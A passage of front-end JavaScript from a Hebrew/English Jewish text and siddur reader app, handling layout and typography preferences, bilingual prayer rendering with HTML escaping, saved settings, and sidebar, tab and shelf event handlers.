            if (!(chunkAnchor && restoreReaderChunkAnchor(chunkAnchor)) && scrollState) {
                requestAnimationFrame(() => restoreReaderScrollState(scrollState));
            }

            bindSelectionInsightsEvents();
            // Start loading the commentary for the verse in view (once the
            // scroll position has been restored and settled).
            ensureCommentaryPreloader()?.refresh();

            // Set up section visibility observer and scroll-up loader after render
            setTimeout(() => {
                setupSectionScrollObserver();
                setupScrollUpListener();
                // Initialise buttons for the current visible chunk
                updateReaderButtonsForChunk(infiniteReaderState.currentVisibleChunkIndex);
            }, 60);

            if (shouldLoadNextTextChunk(260)) {
                void loadNextTextChunk();
            }
        }

        // `adoptRenderedText`: the rows on the page came from the server, so
        // they are redrawn in place rather than faded out and back in.
        function applyReaderPreferences({ adoptRenderedText = false } = {}) {
            const layout = getNormalizedReaderLayout();
            appState.prefs.readerLayout = layout;
            syncReaderDisplayRoute();

            reader.style.setProperty('--reader-font-size', `${appState.prefs.fontSize}px`);
            reader.style.setProperty('--reader-line-height', `${appState.prefs.lineHeight}`);

            if (window.currentTextPayload && appState.currentView?.type === 'text') {
                const sourcesDiv = document.getElementById('readerSources');
                const hasRenderedText = Boolean(sourcesDiv && sourcesDiv.children.length > 0);
                // M-6: a layout/vowel/size toggle fades the rebuilt text in
                // rather than snapping; nothing to fade from on the first
                // render, so that case skips straight to rendering.
                if (hasRenderedText && !adoptRenderedText) {
                    swapContent(sourcesDiv, () => renderCurrentTextByLayout({ preserveScroll: hasRenderedText }));
                } else {
                    // Adopting the server's rows: nothing above them changes, so
                    // there is no position to hold (holding one moved the page).
                    renderCurrentTextByLayout({ preserveScroll: hasRenderedText && !adoptRenderedText });
                }
            }
            // The siddur draws its own layout / vowels / cantillation.
            if (appState.currentView?.type === 'siddur') window.ShelahSiddur?.rerender();

            const sizePx = `${appState.prefs.fontSize}px`;
            const lineHeight = String(appState.prefs.lineHeight);

            document.querySelectorAll('#reader #readerContent, #reader #prayer-display').forEach(el => {
                el.style.fontSize = sizePx;
                el.style.lineHeight = lineHeight;
            });

            document.querySelectorAll('#reader .source-he, #reader .source-en').forEach(el => {
                el.style.fontSize = '';
                el.style.lineHeight = '';
            });

            const textViewActive = Boolean(window.currentTextPayload && appState.currentView?.type === 'text');
            if (!textViewActive) {
                document.querySelectorAll('#reader .source-grid').forEach(grid => {
                    grid.classList.remove('lg:grid-cols-2', 'lg:grid-cols-1', 'layout-reverse');
                    grid.classList.add(isDualColumnReaderLayout(layout) ? 'lg:grid-cols-2' : 'lg:grid-cols-1');
                    if (layout === 'bilingual-reverse') {
                        grid.classList.add('layout-reverse');
                    }
                });
            }

            document.querySelectorAll('#reader .source-he').forEach(el => {
                el.classList.toggle('hidden', layout === 'english');
            });

            document.querySelectorAll('#reader .source-en').forEach(el => {
                el.classList.toggle('hidden', layout === 'hebrew');
            });

            if (window.currentPrayerContent) {
                renderPrayerDisplayByLayout();
            }

            syncReaderSettingsVisibility();
            applyShulMode();
        }

        function splitPrayerParagraphs(value = '') {
            const deduped = stripDuplicateLeadingPrayerTitle(
                String(value || ''),
                String(window.currentPrayerName || ''),
            );
            const normalized = normalizeDisplayText(deduped).replaceAll('\r', '').trim();
            if (!normalized) return [];
            return normalized
                .split(/\n{2,}/)
                .map((p) => p.trim())
                .filter(Boolean);
        }

        // Security note (audit P1): rawText here may be either raw
        // Sefaria/prayer-API text (never escaped upstream) or, on the
        // Sefaria-augmented path, already-normalized-but-unescaped text
        // (see paragraphPairs construction in displayPrayer) -- these two
        // functions are the single point where paragraph text becomes
        // HTML, so they escape unconditionally rather than trusting an
        // upstream isHtml flag that doesn't cover every caller. They use
        // escapeDisplayTextPreservingEmphasis() rather than escapeHtml()
        // so Sefaria's <b>/<strong>/<i>/<em> rubric emphasis survives.
        function renderHebrewParagraph(rawText = '', includeTransliteration = true) {
            const displayText = applyHebrewDisplaySettings(rawText || '');
            if (!displayText) {
                return `<p class="text-slate-300 italic">${t('shell.no_hebrew_text_in_source')}</p>`;
            }
            return `<p class="font-hebrew" lang="he">${escapeDisplayTextPreservingEmphasis(displayText)}</p>${includeTransliteration ? transliterationMarkup(displayText) : ''}`;
        }

        function renderEnglishParagraph(rawText = '') {
            const displayText = String(rawText || '').trim();
            if (!displayText) {
                return `<p class="text-slate-300 italic">${t('shell.no_english_translation_in_source')}</p>`;
            }
            return `<p class="font-serif">${escapeDisplayTextPreservingEmphasis(displayText)}</p>`;
        }

        function renderPrayerBilingualRow(layout, { heText = '', enText = '', isHeader = false }) {
            const heDisplay = applyHebrewDisplaySettings(heText || '');
            const enDisplay = String(enText || '').trim();
            const rowPadding = isHeader ? 'pt-3 pb-2' : 'py-2';

            const heHeading = heDisplay ? escapeDisplayTextPreservingEmphasis(heDisplay) : '&nbsp;';
            const enHeading = enDisplay ? escapeDisplayTextPreservingEmphasis(enDisplay) : '&nbsp;';
            const hebrewContent = isHeader
                ? `<h3 class="font-hebrew text-xl font-bold" lang="he">${heHeading}</h3>`
                : renderHebrewParagraph(heText, true);
            const englishContent = isHeader
                ? `<h3 class="font-serif text-xl font-bold">${enHeading}</h3>`
                : renderEnglishParagraph(enText);

            if (layout === 'interleaved') {
                return `
                    <div class="prayer-clean-row border-b border-slate-200 last:border-b-0 ${rowPadding}">
                        <div class="prayer-clean-he text-start" dir="rtl" lang="he">${hebrewContent}</div>
                        <div class="prayer-clean-en text-start mt-2" dir="ltr">${englishContent}</div>
                    </div>
                `;
            }

            const hebrewColumn = `<div class="prayer-clean-he text-start" dir="rtl" lang="he">${hebrewContent}</div>`;
            const englishColumn = `<div class="prayer-clean-en" dir="ltr">${englishContent}</div>`;
            const columns = layout === 'bilingual-reverse' ? [englishColumn, hebrewColumn] : [hebrewColumn, englishColumn];

            return `
                <div class="prayer-clean-row prayer-clean-row-dual grid grid-cols-1 lg:grid-cols-2 gap-4 border-b border-slate-200 last:border-b-0 ${rowPadding}">
                    ${columns[0]}
                    ${columns[1]}
                </div>
            `;
        }

        // Rows for the side-by-side and interleaved layouts.
        function prayerBilingualRows(layout, paragraphPairs) {
            if (paragraphPairs.length > 0) {
                return paragraphPairs.map((pair) => renderPrayerBilingualRow(layout, {
                    heText: pair.he || '',
                    enText: pair.en || '',
                    isHeader: pair.type === 'header',
                })).join('');
            }
            const heParagraphs = splitPrayerParagraphs(window.currentPrayerContent.he || '');
            const enParagraphs = splitPrayerParagraphs(window.currentPrayerContent.en || '');
            const maxRows = Math.max(heParagraphs.length, enParagraphs.length, 1);
            return Array.from({ length: maxRows }, (_, idx) => renderPrayerBilingualRow(layout, {
                heText: heParagraphs[idx] || '',
                enText: enParagraphs[idx] || '',
                isHeader: false,
            })).join('');
        }

        // The prayer arrived as HTML: one row with the text as the server sent it.
        function prayerHtmlSingleLanguageMarkup(lang, contentRaw) {
            const dir = lang === 'he' ? 'rtl' : 'ltr';
            const contentDisplay = lang === 'he'
                ? applyHebrewDisplaySettings(contentRaw)
                : contentRaw;
            const fontClass = lang === 'he' ? 'font-hebrew' : 'font-serif';
            const translit = lang === 'he' ? transliterationMarkup(normalizeDisplayText(contentRaw || '')) : '';
            // Some Sefaria sources (e.g. Havdala in Siddur Sefard) have no
            // English translation at all -- without this, a single-language
            // English view renders a blank content pane instead of an
            // explanation (audit C4). Matches the placeholder already used
            // by renderHebrewParagraph/renderEnglishParagraph below.
            const isEmpty = !String(contentDisplay || '').trim();
            const emptyNote = lang === 'he'
                ? t('shell.no_hebrew_text_in_source')
                : t('shell.no_english_translation_in_source');
            const bodyMarkup = isEmpty
                ? `<p class="text-slate-300 italic">${emptyNote}</p>`
                : `<div class="${fontClass}">${contentDisplay}</div>${translit}`;

            return `
                <div class="prayer-clean-lines">
                    <div class="prayer-clean-row border-b border-slate-200 last:border-b-0 py-2">
                        <div class="${lang === 'he' ? 'prayer-clean-he text-start' : 'prayer-clean-en'}" dir="${dir}"${lang === 'he' ? ' lang="he"' : ''}>
                            ${bodyMarkup}
                        </div>
                    </div>
                </div>
            `;
        }

        function prayerParagraphSingleLanguageMarkup(lang, contentRaw) {
            const dir = lang === 'he' ? 'rtl' : 'ltr';
            const paragraphs = splitPrayerParagraphs(contentRaw);
            const list = (paragraphs.length ? paragraphs : [String(contentRaw || '')]).map((paragraph) => {
                const rendered = lang === 'he'
                    ? renderHebrewParagraph(paragraph, true)
                    : renderEnglishParagraph(paragraph);
                return `
                    <div class="prayer-clean-row border-b border-slate-200 last:border-b-0 py-2">
                        <div class="${lang === 'he' ? 'prayer-clean-he text-start' : 'prayer-clean-en'}" dir="${dir}"${lang === 'he' ? ' lang="he"' : ''}>${rendered}</div>
                    </div>
                `;
            }).join('');
            return `<div class="prayer-clean-lines">${list}</div>`;
        }

        function prayerDisplayMarkup(layout, selectedLang) {
            if (layout === 'bilingual' || layout === 'bilingual-reverse' || layout === 'interleaved') {
                const pairs = Array.isArray(window.currentPrayerParagraphPairs) ? window.currentPrayerParagraphPairs : [];
                return `<div class="prayer-clean-lines">${prayerBilingualRows(layout, pairs)}</div>`;
            }
            const lang = selectedLang || (layout === 'hebrew' ? 'he' : 'en');
            const contentRaw = window.currentPrayerContent[lang] || window.currentPrayerContent.en || '';
            return window.currentPrayerIsHtml && (lang === 'he' || lang === 'en')
                ? prayerHtmlSingleLanguageMarkup(lang, contentRaw)
                : prayerParagraphSingleLanguageMarkup(lang, contentRaw);
        }

        function renderPrayerDisplayByLayout(selectedLang = null) {
            const contentDiv = document.getElementById('prayer-display');
            if (!contentDiv || !window.currentPrayerContent) return;

            contentDiv.innerHTML = prayerDisplayMarkup(getNormalizedReaderLayout(), selectedLang);

            const sizePx = `${appState.prefs.fontSize}px`;
            const lineHeight = String(appState.prefs.lineHeight);
            contentDiv.style.fontSize = sizePx;
            contentDiv.style.lineHeight = lineHeight;

            // Prayer content is re-rendered dynamically; force descendants to inherit
            // current reader typography so size/density controls always apply.
            contentDiv.querySelectorAll('*').forEach((el) => {
                if (!el.classList.contains('text-xs')) {
                    el.style.fontSize = 'inherit';
                }
                el.style.lineHeight = 'inherit';
            });
        }

        function normalizeComparablePrayerTitle(value = '') {
            return normalizeDisplayText(String(value || ''))
                .toLowerCase()
                .replace(/[^a-z0-9\u0590-\u05ff\s]/gi, ' ')
                .replace(/\s+/g, ' ')
                .trim();
        }

        function stripDuplicateLeadingPrayerTitle(rawContent = '', prayerTitle = '') {
            const normalizedTitle = normalizeComparablePrayerTitle(prayerTitle);
            if (!normalizedTitle) return String(rawContent || '');

            const normalized = normalizeDisplayText(String(rawContent || ''));
            if (!normalized) return '';

            const paragraphs = normalized
                .split(/\n{2,}/)
                .map((part) => part.trim())
                .filter(Boolean);

            if (!paragraphs.length) return normalized;

            const firstComparable = normalizeComparablePrayerTitle(paragraphs[0]);
            const isDuplicateTitle = firstComparable
                && (firstComparable === normalizedTitle
                    || firstComparable.startsWith(`${normalizedTitle} `)
                    || normalizedTitle.startsWith(`${firstComparable} `));

            if (!isDuplicateTitle) return normalized;
            return paragraphs.slice(1).join('\n\n');
        }

        function hydratePreferences() {
            try {
                const saved = JSON.parse(localStorage.getItem(APP_PREFS_KEY) || '{}');
                appState.prefs = {
                    ...appState.prefs,
                    ...saved,
                };
            } catch {
                // Keep defaults when no saved prefs are available.
            }

            const legacyCommunityMap = {
                Ashkenazi: 'Ashkenaz',
                Sefardi: 'Sefardic',
                Sephardi: 'Sefardic',
                Mizrahi: 'Iraqi',
                'Turkish-Ottoman Sefardic': 'Turkish-Ottoman',
                'turkish-ottoman-sefardic': 'Turkish-Ottoman',
                'Legacy Customs DB': 'Ashkenaz',
            };
            if (legacyCommunityMap[appState.prefs.community]) {
                appState.prefs.community = legacyCommunityMap[appState.prefs.community];
            }
            // The community setting (state.js getMinhag): only a known value is kept.
            const normalizeMinhag = window.ShelahState?.normalizeMinhag;
            if (normalizeMinhag) {
                const minhag = normalizeMinhag(appState.prefs.minhag);
                if (minhag) appState.prefs.minhag = minhag;
                else delete appState.prefs.minhag;
            }

            const legacyShowSidebars = appState.prefs.showSidebars !== false;
            if (typeof appState.prefs.showLeftSidebar !== 'boolean') {
                appState.prefs.showLeftSidebar = legacyShowSidebars;
            }
            if (typeof appState.prefs.showRightSidebar !== 'boolean') {
                appState.prefs.showRightSidebar = false;
            }
            delete appState.prefs.showSidebars;

            appState.prefs.metadataFilters = normalizeMetadataFilters(appState.prefs.metadataFilters || {});
            if (appState.prefs.readerLayout === 'stacked') {
                appState.prefs.readerLayout = 'interleaved';
            }

            if (!['bilingual', 'bilingual-reverse', 'interleaved', 'english', 'hebrew'].includes(appState.prefs.readerLayout)) {
                appState.prefs.readerLayout = 'bilingual';
            }

            const layoutManuallySet = localStorage.getItem(READER_LAYOUT_MANUAL_KEY) === '1';
            if (regionalDefaults.language === 'he' && !layoutManuallySet) {
                appState.prefs.readerLayout = 'hebrew';
            }

            appState.prefs.webSearch = appState.prefs.webSearch !== false;
            appState.prefs.transliteration = Boolean(appState.prefs.transliteration);
            appState.prefs.showVowels = appState.prefs.showVowels !== false;
            appState.prefs.showCantillation = appState.prefs.showCantillation !== false;
            appState.prefs.shulMode = Boolean(appState.prefs.shulMode);
            appState.prefs.shulAutoScroll = Boolean(appState.prefs.shulAutoScroll);
            appState.prefs.shulScrollSpeed = Number(appState.prefs.shulScrollSpeed || 28);
            appState.prefs.theme = normalizeThemePreference(appState.prefs.theme || 'system');

            setThemePreference(appState.prefs.theme, { persist: false });

            syncPrefsInputsFromState();

            importShelfFromHashIfPresent();

            applyReaderPreferences();
            applySidebarVisibility();
            renderPersonalShelf();
            updateBookmarkButton();

            preferencesHydrated = true;
            window.ShelahState?.announceMinhag?.();
            if (pendingInitialRoute) {
                const route = pendingInitialRoute;
                pendingInitialRoute = null;
                hydrateRoute(route, { isInitial: true });
            }
        }

        async function openShelfItem(type, value, label) {
            if (type === 'text') {
                await readText(value);
                return;
            }
            if (type === 'prayer') {
                await displayPrayer(value);
                return;
            }
            if (type === 'siddur') {
                await displaySiddur(value);
                return;
            }
            if (type === 'community') {
                await displayCommunity(value);
                return;
            }
            if (type === 'history') {
                displayAskHistoryPage();
                return;
            }
            if (type === 'ask') {
                // Stored answer by id; a legacy question-text entry is matched to
                // the stored answer (and rewritten to its id); otherwise ask again.
                const result = window.ShelahAskHistory
                    ? await window.ShelahAskHistory.resolveShelfAsk({ value, label }, {
                        signedIn: askHistoryAuthState() === 'signed-in',
                        fetchEntry: fetchAskHistoryEntry,
                        searchHistory: (q) => fetchAskHistoryPage({ q, limit: 10 }),
                    })
                    : { reask: value || label || '' };
                if (result.migrateTo) promoteShelfAsk(value, result.migrateTo);
                if (result.staleId) dropShelfAsk(result.staleId);
                if (result.item) {
                    openStoredAskAnswer(result.item);
                    return;
                }
                // Asked from the shelf, not the search bar: the panel carries the wait.
                await handleAiSearch(result.reask || '', { origin: 'panel' });
            }
        }

        // The AI mode, community and web-search switch are picked in the chat's
        // settings menu (conversation-ui.js), which saves them here as the defaults.
        window.ShelahPrefs = {
            set(key, value) {
                const valid = key === 'webSearch' ? typeof value === 'boolean' : ['mode', 'community'].includes(key);
                if (!valid || appState.prefs[key] === value) return;
                appState.prefs[key] = value;
                savePrefs();
            },
            // state.js setMinhag() has already updated appState.prefs.
            save() {
                savePrefs();
            },
        };

        if (openAiSettingsBtn) {
            openAiSettingsBtn.addEventListener('click', () => {
                closeSettingsMenu();
                window.ShelahConversationUI?.openSettings(settingsMenuBtn);
            });
        }

        if (themeSegmented) {
            const themeOptions = () => Array.from(themeSegmented.querySelectorAll('[data-theme-option]'));
            themeSegmented.addEventListener('click', (event) => {
                const opt = /** @type {Element} */ (event.target).closest?.('[data-theme-option]');
                if (opt) setThemePreference(opt.getAttribute('data-theme-option'));
            });
            // Arrow keys move and select together (radio-group behaviour); Home / End jump.
            themeSegmented.addEventListener('keydown', (event) => {
                const opts = themeOptions();
                const index = opts.findIndex((opt) => opt === document.activeElement);
                if (index < 0) return;
                const rtl = document.documentElement.dir === 'rtl';
                const step = { ArrowRight: rtl ? -1 : 1, ArrowDown: 1, ArrowLeft: rtl ? 1 : -1, ArrowUp: -1 }[event.key];
                let target = -1;
                if (step) target = (index + step + opts.length) % opts.length;
                else if (event.key === 'Home') target = 0;
                else if (event.key === 'End') target = opts.length - 1;
                if (target < 0) return;
                event.preventDefault();
                setThemePreference(opts[target].getAttribute('data-theme-option'));
                opts[target].focus();
            });
        }

        readerLayoutSelect.addEventListener('change', () => {
            appState.prefs.readerLayout = readerLayoutSelect.value;
            localStorage.setItem(READER_LAYOUT_MANUAL_KEY, '1');
            releaseRouteDisplayPref('layout');
            savePrefs();
            applyReaderPreferences();
        });

        readerFontSize.addEventListener('input', () => {
            appState.prefs.fontSize = Number(readerFontSize.value);
            updateReaderRangeFill(readerFontSize);
            releaseRouteDisplayPref('size');
            savePrefs();
            applyReaderPreferences();
        });

        readerLineHeight.addEventListener('input', () => {
            appState.prefs.lineHeight = Number(readerLineHeight.value);
            updateReaderRangeFill(readerLineHeight);
            savePrefs();
            applyReaderPreferences();
        });

        if (transliterationToggle) {
            transliterationToggle.addEventListener('change', () => {
                appState.prefs.transliteration = transliterationToggle.checked;
                releaseRouteDisplayPref('translit');
                savePrefs();
                applyReaderPreferences();
            });
        }

        if (shulModeToggle) {
            shulModeToggle.addEventListener('change', () => {
                appState.prefs.shulMode = shulModeToggle.checked;
                savePrefs();
                applyShulMode();
            });
        }

        if (shulAutoScrollToggle) {
            shulAutoScrollToggle.addEventListener('change', () => {
                appState.prefs.shulAutoScroll = shulAutoScrollToggle.checked;
                savePrefs();
                applyShulMode();
            });
        }

        if (shulScrollSpeed) {
            shulScrollSpeed.addEventListener('input', () => {
                appState.prefs.shulScrollSpeed = Number(shulScrollSpeed.value || 28);
                updateReaderRangeFill(shulScrollSpeed);
                savePrefs();
                if (appState.prefs.shulMode && appState.prefs.shulAutoScroll) {
                    startShulAutoScroll();
                }
            });
        }

        if (showVowelsToggle) {
            showVowelsToggle.addEventListener('change', () => {
                appState.prefs.showVowels = showVowelsToggle.checked;
                releaseRouteDisplayPref('vowels');
                savePrefs();
                applyReaderPreferences();
            });
        }

        if (showCantillationToggle) {
            showCantillationToggle.addEventListener('change', () => {
                appState.prefs.showCantillation = showCantillationToggle.checked;
                releaseRouteDisplayPref('taamim');
                savePrefs();
                applyReaderPreferences();
            });
        }

        bookmarkCurrentBtn.addEventListener('click', toggleBookmarkCurrent);
        if (semanticBookmarkBtn) {
            semanticBookmarkBtn.addEventListener('click', saveSemanticBookmark);
            // Explicit, scope-independent signal for static/js/reader-ui.js's
            // installSemanticBookmarking() guard — do not
            // remove until the inline copy above is deleted.
            window.__shelahLegacyBookmarkBound = true;
        }
        if (closeLeftSidebarBtn) {
            closeLeftSidebarBtn.addEventListener('click', closeMobilePanels);
        }
        // Closing the commentary puts the reader back on the verse it was about.
        [closeRightSidebarBtn, hideRightSidebarBtn].forEach((button) => {
            button?.addEventListener('click', restoreCommentaryFocus);
        });

        if (closeRightSidebarBtn) {
            closeRightSidebarBtn.addEventListener('click', closeMobilePanels);
        }
        if (mobileDrawerBackdrop) {
            mobileDrawerBackdrop.addEventListener('click', closeMobilePanels);
        }
        if (hideLeftSidebarBtn) {
            hideLeftSidebarBtn.addEventListener('click', () => setSidebarVisibility('left', false));
        }
        if (hideRightSidebarBtn) {
            hideRightSidebarBtn.addEventListener('click', () => setSidebarVisibility('right', false));
        }
        if (showLeftSidebarTopBtn) {
            showLeftSidebarTopBtn.addEventListener('click', () => setSidebarVisibility('left', true));
        }
        if (mobileBottomTabs) {
            mobileBottomTabs.querySelectorAll('[data-mobile-tab]').forEach((btn) => {
                btn.addEventListener('click', () => {
                    const tab = btn.dataset.mobileTab;
                    if (tab === 'home') {
                        setActiveMobileTab('home');
                        setMobileSearchExpanded(false);
                        goHome();
                        window.setTimeout(() => {
                            scrollPrimaryToTop('smooth');
                        }, 80);
                        return;
                    }
                    if (tab === 'search') {
                        setActiveMobileTab('search');
                        setMobileSearchExpanded(true);
                        closeMobilePanels();
                        const isTextView = appState.currentView?.type === 'text' && !reader?.classList.contains('hidden');
                        if (!isTextView) {
                            window.setTimeout(() => {
                                scrollPrimaryToTop('smooth');
                            }, 40);
                        }
                        if (searchInput) {
                            searchInput.focus({ preventScroll: true });
                        }
                        return;
                    }
                    if (tab === 'library') {
                        setActiveMobileTab('library');
                        setMobileSearchExpanded(false);
                        if (isMobileViewport()) {
                            openMobilePanel('left');
                        } else {
                            setSidebarVisibility('left', true);
                        }
                        return;
                    }
                    if (tab === 'daily') {
                        setActiveMobileTab('daily');
                        setMobileSearchExpanded(false);
                        closeMobilePanels();
                        focusHomeDailySection();
                    }
                });
            });
            setActiveMobileTab('home');
            // Keep the pill on its tab through rotation, font loading and language
            // changes (label widths / bar height can shift).
            if (typeof ResizeObserver === 'function') {
                new ResizeObserver(() => syncMobileTabIndicator({ animate: false })).observe(mobileBottomTabs);
            }
            void document.fonts?.ready?.then(() => syncMobileTabIndicator({ animate: false }));
        }

        if (mainContainer) {
            mainContainer.addEventListener('scroll', handleInfiniteReaderScroll, { passive: true });
        }
        window.addEventListener('scroll', handleInfiniteReaderScroll, { passive: true });

        window.addEventListener('resize', () => {
            syncReaderTopBarOffset();
            applySidebarVisibility();
            if (userProfileMenu && !userProfileMenu.classList.contains('hidden')) {
                positionUserProfileMenu();
            }
            if (appState.prefs.shulMode) {
                applyShulMode();
            }
        });

        // Close menus when clicking outside them
        document.addEventListener('click', (e) => {
            // Close user profile menu if clicking outside of it
            if (userProfileMenuContainer && !userProfileMenuContainer.contains(/** @type {Node} */ (e.target))) {
                closeUserProfileMenu();
            }
            // Close settings menu if clicking outside of it
            if (settingsMenuContainer && !settingsMenuContainer.contains(/** @type {Node} */ (e.target))) {
                closeSettingsMenu();
            }
        });

        if (settingsMenuBtn) {
            settingsMenuBtn.addEventListener('click', (e) => {
                e.stopPropagation();
                toggleSettingsMenu();
            });
        }

        window.addEventListener('resize', () => {
            if (!settingsPanel || settingsPanel.classList.contains('hidden')) return;
            positionSettingsPanel();
        });
        window.addEventListener('orientationchange', () => {
            if (!settingsPanel || settingsPanel.classList.contains('hidden')) return;
            positionSettingsPanel();
        });

        if (userProfileMenuBtn) {
            userProfileMenuBtn.addEventListener('click', (e) => {
                e.stopPropagation();
                toggleUserProfileMenu();
            });
        }

        if (readerSettingsBtn) {
            readerSettingsBtn.addEventListener('click', (e) => {
                e.stopPropagation();
                toggleReaderSettingsPanel();
            });
        }

        if (readerLibraryTopBarBtn) {
            readerLibraryTopBarBtn.addEventListener('click', (e) => {
                e.stopPropagation();
                if (appState.prefs.shulMode) {
                    void toggleShulLibrarySidebar();
                } else {
                    toggleLeftSidebar();
                }
            });
        }

        if (readerCommentaryTopBarBtn) {
            readerCommentaryTopBarBtn.addEventListener('click', (e) => {
                e.stopPropagation();
                // On a phone the sheet starts rising first and the commentary is
                // built once its first frame is on screen: building it first held
                // the main thread for the opening frames, so on a slower phone
                // the slide was over before it was ever drawn and the sheet
                // seemed to fade in.
                if (isMobileViewport()) {
                    openMobilePanel('right');
                    afterFirstFrame(fillCommentaryForButton);
                    return;
                }
                fillCommentaryForButton();
                // Unconditional (not just when currently hidden): this is
                // what actually re-runs applySidebarVisibility() so the
                // commentaryAvailableForCurrentSelection flip above takes
                // effect and the column renders -- setting the state var
                // alone doesn't touch the DOM.
                setSidebarVisibility('right', true);
            });
        }

        function fillCommentaryForButton() {
            if (isCommentaryEligiblePrimaryText()
                && (selectionCommentaryState.mode === 'reading' || !commentaryAvailableForCurrentSelection)) {
                // No passage selected: list the commentary on the verse
                // being read (loaded ahead of time) and follow the reader.
                void startReadingCommentary();
            } else if (!commentaryAvailableForCurrentSelection) {
                resetSelectionInsights();
                setCommentaryAvailability(true);
                showSelectionInsights();
            }
        }

        if (closeChapterGridModalBtn) {
            closeChapterGridModalBtn.addEventListener('click', () => {
                closeChapterGrid();
            });
        }

        if (chapterGridItems) {
            chapterGridItems.addEventListener('click', (e) => {
                const button = /** @type {Element} */ (e.target).closest('.chapter-grid-item');
                if (!button) return;
                const targetRef = String(button.dataset.ref || '').trim();
                if (!targetRef) return;
                closeChapterGrid();
                void readText(targetRef, { skipNavigationGrid: true });
            });
        }

        if (chapterGridParashaStrip) {
            chapterGridParashaStrip.addEventListener('click', (e) => {
                const button = /** @type {Element} */ (e.target).closest('.chapter-grid-parasha-link');
                if (!button) return;
                const targetRef = String(button.dataset.ref || '').trim();
                if (!targetRef) return;
                closeChapterGrid();
                void readText(targetRef, { skipNavigationGrid: true });
            });
        }

        if (chapterGridModal) {
            chapterGridModal.addEventListener('click', (e) => {
                if (e.target === chapterGridModal) {
                    closeChapterGrid();
                }
            });
        }

        if (brandHomeBtn) {
            brandHomeBtn.addEventListener('dblclick', (e) => {
                if (e.shiftKey) {
                    e.preventDefault();
                    openDevtoolsInspector();
                }
            });
        }

        if (closeDevtoolsInspectorBtn) {
            closeDevtoolsInspectorBtn.addEventListener('click', closeDevtoolsInspector);
        }

        const closeLibraryCategoryBtn = document.getElementById('closeLibraryCategoryBtn');
        if (closeLibraryCategoryBtn) {
            closeLibraryCategoryBtn.addEventListener('click', closeLibraryCategory);
        }
        const libraryCategoryModalEl = document.getElementById('libraryCategoryModal');
        if (libraryCategoryModalEl) {
            libraryCategoryModalEl.addEventListener('click', e => {
                if (e.target === libraryCategoryModalEl) closeLibraryCategory();
            });
        }

        const privacyDataModalEl = document.getElementById('privacyDataModal');
        if (privacyDataModalEl) {
            privacyDataModalEl.addEventListener('click', e => {
                if (e.target === privacyDataModalEl) closePrivacyDataModal();
            });
        }
        if (exportCitationBtn) {
            exportCitationBtn.addEventListener('click', () => {
                void exportCurrentCitation();
            });
        }
        if (personalShelf) {
            personalShelf.addEventListener('click', async (e) => {
                const clearBtn = /** @type {Element} */ (e.target).closest('[data-action="clear-recents"]');
                if (clearBtn) {
                    const shelf = getShelfData();
                    shelf.recent = [];
                    saveShelfData(shelf);
                    renderPersonalShelf();
                    return;
                }

                const itemBtn = /** @type {Element} */ (e.target).closest('.shelf-open');
                if (!itemBtn) return;
                const type = itemBtn.dataset.type;
                const value = itemBtn.dataset.value;
                const label = itemBtn.dataset.label;
                await openShelfItem(type, value, label);
            });

            personalShelf.addEventListener('contextmenu', (e) => {
                const itemBtn = /** @type {Element} */ (e.target).closest('.shelf-open');
                if (!itemBtn) return;

                const bucket = String(itemBtn.dataset.shelfBucket || '').trim();
                if (bucket !== 'recent') {
                    return;
                }

                const type = itemBtn.dataset.type;
                const value = itemBtn.dataset.value;
                if (!type || !value) return;

                e.preventDefault();
                removeRecentShelfItem(type, value);
            });
        }

        // ─── FULL LIBRARY INDEX (TOPICS + TEXTS) ───────────────────────────
        let libraryIndexData = null;

        function getLibraryNodeChildren(node) {
            if (!node || typeof node !== 'object') return [];
            if (Array.isArray(node.contents) && node.contents.length) return node.contents;
            if (Array.isArray(node.children) && node.children.length) return node.children;
            return [];
        }

        function getLibraryNodeLabels(node) {
            if (!node || typeof node !== 'object') {
                return { en: '', he: '', display: '' };
            }
            const en = String(node.title || node.category || node.key || '').trim();
            const he = String(node.heTitle || node.heCategory || '').trim();
            const fallbackHe = isHebrewMode()
                ? (
                    getHebrewStaticLabel(withHebrewBookName(en))
                    || getHebrewStaticLabel(en)
                    || localizeLooseHebrewPhrase(withHebrewBookName(en))
                    || localizeLooseHebrewPhrase(en)
                )
                : '';
            return {
                en,
                he,
                display: isHebrewMode() ? (he || fallbackHe || en) : (en || he),
            };
        }

        const TANAKH_EN_HE_LABELS = {
            'Genesis': 'Bereishit',
            'Exodus': 'Shemot',
            'Leviticus': 'Vayikra',
            'Numbers': 'Bamidbar',
            'Deuteronomy': 'Devarim',
            'Joshua': 'Yehoshua',
            'Judges': 'Shoftim',
            'I Samuel': 'Shmuel I',
            'II Samuel': 'Shmuel II',
            'I Kings': 'Melakhim I',
            'II Kings': 'Melakhim II',
            'Isaiah': 'Yeshayahu',
            'Jeremiah': 'Yirmiyahu',
            'Ezekiel': 'Yechezkel',
            'Hosea': 'Hoshea',
            'Joel': 'Yoel',
            'Obadiah': 'Ovadiah',
            'Jonah': 'Yonah',
            'Nahum': 'Nachum',
            'Habakkuk': 'Chavakuk',
            'Zephaniah': 'Tzefaniah',
            'Haggai': 'Chaggai',
            'Malachi': 'Malakhi',
            'Psalms': 'Tehillim',
            'Proverbs': 'Mishlei',
            'Song of Songs': 'Shir HaShirim',
            'Ecclesiastes': 'Kohelet',
            'Lamentations': 'Eicha',
        };

        function withHebrewBookName(label) {
            const base = String(label || '').trim();
            if (!base || hasParenthetical(base)) return base;
            const suffix = TANAKH_EN_HE_LABELS[base];
            if (!suffix) return base;
            return `${base} (${suffix})`;
        }

        function normalizeLibraryLookupKey(value) {
            return String(value || '').toLowerCase().replace(/[^a-z0-9]/g, '');
        }

        function shouldHideLibraryNode(node) {
            if (!node || typeof node !== 'object') return true;
            return Boolean(node.hidden);
        }

        function resolveLibraryNodeRef(node) {
            if (!node || typeof node !== 'object') return '';
            const directRef = String(node.firstSectionRef || node.ref || '').trim();
            if (directRef) return directRef;

            const title = String(node.title || '').trim();
            if (!title) return '';
            return title;
        }

        function normalizeLibraryFilterValue(value) {
            return String(value || '').toLowerCase().replace(/\s+/g, ' ').trim();
        }

        function libraryNodeMatchesFilter(node, filterValue) {
            if (!filterValue) return true;

            const labels = getLibraryNodeLabels(node);
            const searchable = `${labels.en} ${labels.he}`.toLowerCase();
            if (searchable.includes(filterValue)) {
                return true;
            }

            return getLibraryNodeChildren(node).some((child) => libraryNodeMatchesFilter(child, filterValue));
        }

        function buildLibraryIndexMarkup(nodes, filterValue = '', depth = 0, maxDepth = 5) {
            if (!Array.isArray(nodes) || depth > maxDepth) return '';

